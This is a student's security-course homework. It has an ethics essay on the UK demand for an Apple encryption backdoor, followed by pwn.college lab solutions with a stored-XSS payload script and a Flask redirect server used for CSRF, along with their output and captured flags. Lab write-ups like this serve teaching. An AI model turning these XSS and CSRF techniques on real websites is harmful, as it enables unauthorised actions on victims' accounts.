---
documentclass: article
papersize: letter
geometry:
- margin=24mm
fontfamily: charter
fontsize: 11pt


title: CS 396 Homework 5
author: Daniel Detore, Section D/LH
date: December 12, 2025
---
<!-- 
exported via:
pandoc src/solutions.md -o solutions.pdf -s --highlight-style=tango
-->

# Problem 1

## 1.2.i

- **Apple**: Their reputation and the public's trust in their products are both at stake. However, so is their time, money, and ability to operate in the UK.
- **UK Home Office**: The trust of the public is at stake. However, so is the possibility of strengthening national security through access to information for investigation.
- **Apple users worldwide**: A backdoor like this would open *all* users' data to snooping, plus make any service that uses ADP insecure by association.
- **All UK Citizens**: Allowing the backdoor would set a dangerous precedent for privacy in the UK.

## 1.2.ii

The main technology in this issue is Apple's Advanced Data Protection (ADP), which end-to-end encrypts users' iCloud data so that not even Apple can access it.

- **Apple**: They create the technology and its security reflects directly on the company. This backdoor would put Apple's entire (massive) userbase at risk of privacy invasion, and they have a track record of disallowing this (even when provided a reason).
- **UK Home Office**: The encryption stands between the government and information theat could be useful. They kept pretty quiet about what they wanted to use the backdoor for, but having the ability to access sensitive information might make investigations, law enforcement, and information gathering easier.
- **Apple users worldwide**: Users encrypting their data with ADP might be criminals or they might be regular people. Either way, they decided to protect their data for a good reason and probably would not like the government having a backdoor to look directly into it at any time for any reason.
- **All UK citizens**: If the UK can simply ask Apple to break their encryption, they could also ask any other big tech company for the same. This could erode UK citizens' ability to keep their data private.

## 1.2.iii

- **Apple**: Vallor specifically mentions that harm can come from a lack of privacy. Weakening ADP would expose users to identity theft, extortion, espionage, and loss of autonomy that undermine the privacy a user expects from ADP. As a tech company, Apple has a responsibility to prevent these harms and minimize risks to users' data.
- **UK Government**: The government obviously must protect its citizens. The ability to view sensitive information could be immensely useful in stopping crime, terrorism, and other threats. To the UK Home Office, the possibility of harm from the backdoor is much less important than the harm that could come from their inability to access the sensitive data.


## 1.2.iv
The main tension is between privacy and autonomy for the users against safety and security for the government. 

The possible harms from having a backdoor are immense, and uncontrollable if successfully exploited. As mentioned earlier these harms include identity theft, extortion, espionage, and loss of autonomy.

The harms from a lack of backdoor seem much smaller. Let's not forget that the UK government already has an array of investigative tools that work without this backdoor. This intrustion also cannot be limited to only suspects under investigation or only citizens of the UK, which opens the door to exploitation and leaks.

If we consider the difference between these levels of risk, Apple's refusal is reasonable and the correct ethical choice.



# 2
## 2.1
This script is based on the code for XSS 6 from class.
```python
# xss2.py
import requests
from pwn import *

session = requests.Session()

content = """
<script>alert("PWNED")</script>
"""

send = session.post("http://challenge.localhost:80/",data={
    'content': content,
})
assert send.ok

p = process("/challenge/victim")

print(p.recvall().decode())
```

- `requests.Session()` creates a Session object so we can send requests.
- We put the payload into `content`. Since the server doesn't check this input at all, we can simply add an HTML element and it will show up as if it were part of the page. Here we send a `<script>` block with the JavaScript `alert` function.
- `session.post` creates a post request to the server with the payload in the `content` field of the form. We check that the request succeeded for debugging purposes.
- We use pwntools to simulate the victim. We simply run `/challenge/victim` and print all of its output.

We open `tmux` and run `/challenge/server` in one pane and `python xss2.py` in another, and get the output:
```
hacker@web-security~xss-2:~$ python css6.py
[+] Starting local process '/challenge/victim': pid 1399
[+] Receiving all data: Done (453B)
[*] Process '/challenge/victim' stopped with exit code 0 (pid 1399)
[...]
Alert triggered! Your reward:
pwn.college{0CbB7SeAcgvKFFVhH1Su7DVnm7W.QX3cTN2wiM2kzMzEzW}
```

# 2.2
This is `mine`, my evil server. It's a minimal version of `/challenge/server`.
```python
#!/usr/bin/exec-suid -- /usr/bin/python3 -I

import flask

app = flask.Flask(__name__)

@app.route("/", methods=["GET"])
def challenge_get():
    return redirect("http://challenge.localhost:80/publish")

app.config['SERVER_NAME'] = "hacker.localhost"
app.run("hacker.localhost", 1337)
```

On a GET request to the root directory, `mine` simply redirects the user to `http://challenge.localhost:80/publish`, which publishes all of the visitor's drafts. It is hosted at `http://hacker.localhost:1337/`, which the victim visits.

We also have `csrf1.py`, again based on XSS 6:
```python
import requests
from pwn import *

session = requests.Session()

p = process("/challenge/victim")

print(p.recvall().decode())

# login
login_res = session.post("http://challenge.localhost:80/login",data={
    'username': 'hacker',
    'password': '1337',
})
assert login_res.ok

res = session.get("http://challenge.localhost:80/")
print(res.text)
```
This automates running the victim script and printing the result.

- We have to run the victim first this time so we can steal their cookies. The victim script and my evil server do all of the important work here.
- Login as hacker to view the forum.
- Make sure the login is ok for debugging purposes.
- Print the source of the webpage we get after logging in.


Now we can complete the exploit. Run `tmux`. In one pane, run `/challenge/server`; in another, run `python mine`; in a third, run `csrf1.py`.

```
hacker@web-security~csrf-1:~$ python csrf1.py
[+] Starting local process '/challenge/victim': pid 496
[+] Receiving all data: Done (504B)
[*] Process '/challenge/victim' stopped with exit code 0 (pid 496)
[...]
Visiting http://challenge.localhost:80/
Logging in as admin...
Logged in!
Visiting the attacker's website (http://hacker.localhost:1337/)...
Visited! Go check if the attack worked!

<html><body>
Welcome to pwnpost, now XSS-free (for admin, at least)!<hr>

            <form action=draft method=post>
              Post:<textarea name=content>Write something!</textarea>
              <input type=checkbox name=publish>Publish
              <input type=submit value=Save>
            </form><br><a href=publish>Publish your drafts!</a><hr>
        <h2>Author: admin</h2>pwn.college{syJwGcV2knwlFq6fpptcaqkd61Y.QX3kzMzwiM2kzMzEzW}<hr>
</body></html>
```
From this we can extract our flag, `pwn.college{syJwGcV2knwlFq6fpptcaqkd61Y.QX3kzMzwiM2kzMzEzW}`.